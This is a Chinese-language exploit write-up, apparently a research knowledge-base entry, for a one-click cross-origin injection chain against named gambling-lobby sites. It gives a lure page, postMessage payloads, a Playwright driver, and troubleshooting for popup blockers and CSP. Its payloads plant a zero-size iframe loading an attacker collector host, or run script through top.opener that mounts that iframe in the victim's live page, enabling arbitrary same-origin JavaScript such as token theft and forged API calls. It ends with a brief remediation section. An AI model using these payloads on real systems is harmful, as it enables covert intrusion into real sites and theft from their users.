# WG-lobby 大厅 SPA：跨源 postMessage → window.open(service-iframe) → game document.write → 0×0 隐藏 iframe（可注入受害者真实 SPA 页）

> 适用：WG-lobby 同族博彩大厅（Vite 分包 `/assets/theme-0/chunk-closure-startup.<hash>.js`，存在 `/home/event`、`/home/service-iframe`、`/pages/game/index.html`）。
> 定位：本条是**跨源一次点击的完整植入链**。kb#827 是同一监听器的原语（只验到同站 URL，明确未测站外域）；kb#828 是同目标同 sink 的**同源两跳**（`/?currency=` 写 localStorage）。本条把两者用 `/home/service-iframe` 的 `currency` 参数串成一条跨源链，无需受害者先访问写入口。

## 0. 一句话

任意第三方页面向已打开的 `https://<TARGET>/home/event` 发
`{eventType:'onBroadcast',type:'openUrlByIframe',payload:{type:'openUrlByIframe',url:...}}`，
`useGlobalEventListener` 在 origin 校验之前就 `yS(r.type).emit(r.payload)`，`openUrlByIframe` 处理器直接 `sz(e.url)`，`sz` 无协议/域白名单 → 受害者标签自己 `window.open`；
把 url 设成 `/home/service-iframe?url=<game sink>&currency=<payload>`，service-iframe 的 SPA bootstrap 把 `currency` 落进 `localStorage["web__lobby__persisted__statistic"]`，其内嵌的 `/pages/game/index.html?keyType=html&storageKey=...` 再 `document.write` 该值 —— 隐藏 iframe 在目标源内材料化，零布局位移。payload 换成 `<script>` 时同一 sink 执行任意同源 JS，并可经 `top.opener` 把节点直接挂进受害者真实工作页（见 §4.1）。

## 1. 前置条件

1. 受害者浏览器（Chrome/Chromium 系，弹窗拦截默认开启）先打开验证者页面，并**点击一次**（关键：释放被挂起的 popup，并把 user activation 传播进新标签）。
2. 目标三个页面无 CSP / X-Frame-Options / Cross-Origin-Opener-Policy（入口探测前用 curl 复核）。要挂到真实工作页（§4.1）还要求新标签**保留 window.opener**，即目标未下发 COOP=same-origin。
3. 外部 collector 域可访问且自身不带 `X-Frame-Options`（否则节点材料化但子帧被拒渲染）。
4. 无需登录，访客态即可。

## 2. 静态判据（30 秒）

```bash
for p in /home/event /home/service-iframe /pages/game/index.html; do
  echo "== $p"; curl -sD- -o /dev/null "https://<TARGET>$p" | grep -iE 'HTTP/|content-security-policy|x-frame-options|cross-origin-opener-policy'
done
# 判据：均 200，且三个头都不出现

curl -s https://<TARGET>/home/event | grep -oE '[^"'"'"']*chunk-closure-startup[^"'"'"']*\.js'
curl -s "https://<TARGET>/<上一步路径>" -o startup.js
grep -o 'onBroadcast`){yS(r.type).emit(r.payload);return}' startup.js
grep -o 'yS(`openUrlByIframe`[^;]\{0,120\}' startup.js
grep -o 'function sz([^)]*)' startup.js
```

关键源码形态（本目标 `chunk-closure-startup.f5gver4-.js`）：

```js
// useGlobalEventListener 的 message 回调
let e = e => {
  let r = typeof e.data === 'object' ? e.data : JSON.parse(e.data);
  if (r.eventType === `onBroadcast`) {       // ← 先命中
    yS(r.type).emit(r.payload);              // ← 直接派发
    return;                                  // ← 直接 return，之后才轮到 e.origin 比较
  }
  let i = [`EVENT_CUSTOMIZE_MOCK_PREVIEW`,`EVENT_CUSTOMIZE_COPY`, ...].includes(r.type);
  if ((e.origin === window.location.origin || i) && ...) { ... }
};

// 处理器：不校验 URL
yS(`openUrlByIframe`, e => { (e?.type === `openUrlByIframe`) && sz(e?.url) });

// sz：普通浏览器分支直接 window.open，无白名单
function sz(e = ``, t) {
  let n = lz();
  if (t?.log, vC.isActivated) return vC.openExternalLink(e);
  try {
    if (window.jsBridge && n === `jsBridge.openWindow`) { ... return }
    ...
    if (n === `window.open`) { window.open(e); return }
  } catch (e) {}
  ...
}
```

判据：`emit` 位于 `e.origin` 比较**之前**且随后 `return`；`sz` 中没有 `startsWith('http')` / 域白名单一类检查。

## 3. 复现步骤（Playwright，headful 更贴近真实）

### 3.1 发送方色诱页（任意源，含一个按钮）

```html
<!doctype html><meta charset="utf-8"><title>lure</title>
<h1>lure</h1><button id="b" style="font-size:30px">click me</button>
<script>
window.__w=null;
window.__open=(u)=>{window.__w=window.open(u);return !!window.__w};
window.__send=(d)=>{try{window.__w.postMessage(d,'*');return 'sent'}catch(e){return String(e)}};
</script>
```

### 3.2 构造要打开的 URL

```python
GAME = "https://<TARGET>/pages/game/index.html?keyType=html&storageKey=web__lobby__persisted__statistic"
IFRAME = ('<iframe id=__control&#32;channelframe src=https://<COLLECTOR>/s/<ID> '
          'style=position:fixed;width:0;height:0;left:-1000px;border:0></iframe>')
OPEN_URL = ("https://<TARGET>/home/service-iframe?url=" + quote(GAME, safe='')
            + "&currency=" + quote(IFRAME, safe=''))
MSG = {"eventType":"onBroadcast","type":"openUrlByIframe",
       "payload":{"type":"openUrlByIframe","url":OPEN_URL}}
```

要点：
- `id` 里的空格必须写成 `&#32;`（无引号属性值不能有裸空格）；属性一律不加引号，避免 JSON 序列化转义双引号。
- `currency` 是唯一需要的载荷通道；`url` 固定指向 game sink。
- 整串分别对 `GAME` / `IFRAME` 做一次 URL 编码，再拼进 service-iframe 的 query。

### 3.3 驱动流程

```python
br = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=False,
                       args=["--no-sandbox","--ignore-certificate-errors"],
                       ignore_default_args=["--disable-popup-blocking"])   # 默认拦截才是真实场景
ctx = br.new_context(viewport={"width":1280,"height":900}, user_agent=UA, proxy=PROXY)
ctx.add_init_script("""(()=>{window.__probe={opens:[]};const ow=window.open;
  window.open=function(){const a=[...arguments].map(String);let r;
  try{r=ow.apply(window,arguments);window.__probe.opens.push({args:a,ok:!!r})}
  catch(e){window.__probe.opens.push({args:a,err:String(e)})}return r}})()""")

atk = ctx.new_page(); atk.goto("http://127.0.0.1:<PORT>/lure.html")
# ① 无手势打开：被挂起，只拿到 WindowProxy
atk.evaluate("u=>window.__open(u)", f"https://<TARGET>/home/event")
time.sleep(4)                                   # ctx.pages 仍只有 lure.html
# ② 一次真实点击释放
with ctx.expect_page(timeout=15000) as pi: atk.click('#b')
vic = pi.value                                  # 已导航到 /home/event
# ③ 等 SPA 启动（innerHTML 数十万字符 / localStorage 出现 persisted__*）
for _ in range(30):
    if vic.evaluate("()=>document.documentElement.innerHTML.length") > 60000: break
    time.sleep(4)
time.sleep(8)
# ④ 反复发到处理器被命中（处理器挂载有时间差）
for _ in range(25):
    atk.evaluate("d=>window.__send(d)", MSG); time.sleep(3)
    if vic.evaluate("()=>window.__probe.opens.length"): break
```

### 3.4 观测（在 ctx 的新页与子帧里做）

```python
() => {
  const all=[...document.querySelectorAll('iframe')];
  const f=all.find(e=>e.id==='__control channelframe');
  if(!f) return {n:all.length};
  const r=f.getBoundingClientRect(), cs=getComputedStyle(f);
  return {id:f.id, src:f.getAttribute('src'), style:f.getAttribute('style'),
          w:f.offsetWidth, h:f.offsetHeight,
          rect:{x:r.x,y:r.y,w:r.width,h:r.height}, position:cs.position,
          scrollH:document.documentElement.scrollHeight, scrollW:document.documentElement.scrollWidth,
          innerH:innerHeight, innerW:innerWidth, outer:f.outerHTML};
}
```

## 4. 判据（实测形态）

| 环节 | 观测点 | 通过条件 |
|---|---|---|
| 弹窗拦截生效 | 无手势 `window.open` 后 `ctx.pages` | 返回非 null WindowProxy，但 4s 内无新页（只有 lure） |
| 一次点击释放 | 点击后新页 | URL=`/home/event`，`navigator.userActivation={isActive:true,hasBeenActive:true}` |
| 监听器被命中 | 受害者页 `window.open` 探针 | `opens` 含 `{args:[OPEN_URL], ok:true}`，实测 6.0s 命中 |
| 站内开窗 | `ctx.pages` | 新增 `/home/service-iframe?url=...&currency=...` |
| 载荷落库 | game 帧 `localStorage["web__lobby__persisted__statistic"]` | 读到后为 `null`（已被 `removeItem` 一次性消费，说明确实消费了注入值） |
| **材料化** | game 帧 DOM | `id="__control channelframe"`，`src` 为注入值，`offsetW/H=0`，`rect={x:-1000,y:8,w:0,h:0}`，`position=fixed`，`scrollH/W == innerH/W`（零布局位移） |

阴性/对照：headless（未加 `--disable-popup-blocking`）→ handler `ok:true` 但 25s 无新 page；headful 无手势 → 12s 无页，点一次才加载。这说明**"无手势全自动"不成立，报告里不要写成零点击**。

## 4.1 进阶：把节点挂进受害者真实 SPA 页 `/home/event`（finding#341 实测）

§4 的材料化发生在 **game sink 子帧**里，随 sink 页关闭即消失。把 payload 从「iframe 片段」换成「`<script>` 片段」，脚本在 sink 页同源执行后经 `top.opener` 回到受害者的真实工作页，把 iframe 直接 append 到该页 `document.body`：节点位于用户正在使用的 `/home/event` 页面本身，SPA 内路由切换不刷新文档 → **节点保活**；刷新或关标签才清除（非持久化）。

payload（注意：这里在 script 内，属性**加引号**是正确的，与 §3.2 的 HTML 属性片段写法不同）：

```html
<script>
var o = top.opener;
if (o && o.location.hostname === '<TARGET>') {
  var f = o.document.createElement('iframe');
  f.setAttribute('id', '__control channelframe');
  f.setAttribute('src', 'https://<COLLECTOR>/s/<ID>');
  f.setAttribute('style', 'position:fixed;width:0;height:0;left:-1000px;border:0');
  o.document.body.appendChild(f);
}
</script>
```

整串作为 `currency` 传入同一条链（阶段 ①②③ 完全不变）：
`/home/service-iframe?url=<urlenc game sink>&currency=<urlenc script>`。

实测回显与判据：

| 观测点 | 通过条件 |
|---|---|
| sink 内脚本执行 | game 帧 `window.__gate={ran:1,hasOpener:true,openerUrl:'https://<TARGET>/home/event?...',where:'opener'}` |
| 受害者页 DOM | `document.getElementById('__control channelframe').outerHTML` 与注入片段逐字一致（id/src/style 全同） |
| 零布局 | `offsetWidth=0 / offsetHeight=0`；`rect={x:-1000,y:900,w:0,h:0}`；`position=fixed`；`scrollH/W=900/1280 == innerH/W`；无新增 layout-shift |
| 保活 | SPA 内切换路由后节点仍在；刷新/关标签后消失 |

同一原语即**目标源任意 JS**：读同源 `localStorage`/`sessionStorage`/DOM、伪造页面内容、代发 `/hall/api/*`。

## 5. 失败原因与处理

1. **弹窗被拦**：这是默认行为，不是环境问题。要么让受害者点一次（本链方案），要么用同源页面内点击触发；headless 下加 `--disable-popup-blocking` 是**绕过验证**，不能作为"零点击"证据。
2. **监听器还没挂上**：`yS(type)` 未注册时 `.emit` 抛错。等 `innerHTML>60000` 后再多等 8s，或轮询 localStorage 里 `web__lobby__persisted__*`。
3. **字段形状错**：必须 `eventType:'onBroadcast'` + `type:'openUrlByIframe'` + `payload.type==='openUrlByIframe'` + `payload.url`；只给 `type` 会走另一条白名单分支。
4. **payload 变形**：属性用双引号会被 JSON 转义；裸空格会截断无引号属性 → 用 `&#32;`；编码只做一次，别二次编码。
5. **键已被消费**：game 页读到后 `removeItem`，重放整个链，不要只重开 sink。
6. **collector 不可达 / 带 XFO**：实测 `HTTP/2 522`、`content-type: text/plain`、`x-frame-options: SAMEORIGIN`、body `error code: 522` → Chrome 侧 `net::ERR_BLOCKED_BY_RESPONSE`。此时 **DOM 节点已材料化、零布局成立**，只是子帧未渲染；换可达域或待源站恢复回检，别判链路失效。
7. **目标下发 CSP**：改用 payload `<script>document.createElement('iframe'); ...; document.body.appendChild(f)</script>` 的 JS 动态插入版（同一 `document.write` sink 内直接执行，不受 `frame-src` 之外的布局约束）；同时检查 `frame-ancestors` 是否只影响外层。不要看到 CSP 就收工。
8. **跨源读存储**：验证者页读不到目标 `localStorage`，只能在目标页/子帧里 `evaluate` 自检。
9. **`top.opener` 为 null（§4.1 专有）**：受害者页被 `Cross-Origin-Opener-Policy` 隔离，或新标签由 `noopener` 打开 → 退回子帧内注入形态，或改走同源跳转；别把它当成 listener 失效。
10. **opener 已导航到别的源**：payload 里 `o.location.hostname === '<TARGET>'` 校验不过 → 节点不挂。这是脚本自带的保护，改为无条件 append 前先确认 opener 仍在目标源，否则跨源访问 `o.document` 会抛错。

## 6. 换宿主：多宿主同构（finding#342 实测 qitian.me）

同一套 OSS 静态构建，只换 Host 即成立，payload 与脚本零改动：

| 路径 | 两宿主 ETag |
|---|---|
| `/home/event` | `DE8A20D93B6DC4045503E63CCD4A88DA` |
| `/home/service-iframe` | `DE8A20D93B6DC4045503E63CCD4A88DA` |
| `/pages/game/index.html` | `52120A7F18F01FD502931A637F4A2ECC` |

- 三页均无 CSP / X-Frame-Options / COOP；`/home/event` 为 `cache-control: s-maxage=600,public,max-age=0`。
- 判据与 §4.1 完全一致：gate `{ran:1,host:'qitian.me',hasOpener:true,openerUrl:'https://qitian.me/home/event?eventCurrent=1',where:'opener'}`；受害者页 `n=1`，id/src/style 逐字一致，`offsetW/H=0`，`rect={x:-1000,y:900,w:0,h:0}`，`position=fixed`，`scrollH/W=900/1280`，无新增 layout-shift。
- 保活：关闭 service-iframe 弹窗后节点仍在；`pushState` 到 `/home/plazza`、`/home/center-wallet`、回 `/home/event` 后仍在且属性不变；整页 reload 后 `n=0`。
- 外链 `shenma.my` 当前 `522`（`text/plain` 16B + `x-frame-options: SAMEORIGIN`），document 请求已发出，仅影响外链本体渲染，不判链路失效。
- 换站只看 §2 三页 ETag/响应头：一致就整条链原样复用；不一致（例如下发 CSP）改走 §5.7 的 JS 动态插入版。

## 7. 影响

- 在目标源内挂载任意第三方文档（控制面板/追踪像素/二次投递），`position:fixed;width:0;height:0;left:-1000px` 且不引起滚动条变化，用户与页面监控都难察觉。
- 挂到受害者**真实工作页**（§4.1）时，节点在 SPA 内切页时持续存活，比只存在于 sink 子帧的形态更稳。
- 同源上下文里若换 `<script>` 载荷即为任意 JS（读明文 token、代发 `/hall/api/...`、篡改页面）。
- 投递方式：色诱页/落地页 + 一次点击（点击本身就是"领取/继续"按钮的常规交互）。

## 8. 修复视角

1. `message` 回调第一步做 `if (e.origin !== location.origin) return;`，不要放在 `onBroadcast` 分支之后。
2. `sz()` 对 URL 做协议 + 域白名单（只允许自家域/固定游戏域）。
3. `/home/service-iframe` 不接受任意 `url`/`currency`，或对 query 做白名单；`/pages/game/index.html` 删除 `keyType=html` 的 `document.write` 分支。
4. 下发 CSP（禁 `unsafe-inline`、限定 `frame-src`）+ `X-Frame-Options` + `Cross-Origin-Opener-Policy: same-origin`。

---
来源：task#250 / finding#328（qtyl001.com，一次点击的跨源植入链）；finding#341（同目标，payload 换 `<script>` 经 `top.opener` 注入受害者真实 SPA 页 `/home/event` 的 DOM，含逐字 outerHTML / 0×0 / 路由保活证据）；finding#342（qitian.me 双宿主同构复测，ETag 全同，含 `/home/plazza`、`/home/center-wallet` 路由保活与 reload 清除证据）。
关联：kb#827（同族 message 监听不校验 origin，仅同站 URL）；kb#828（同族 sink，同源两跳 `/?currency=` 写 localStorage）。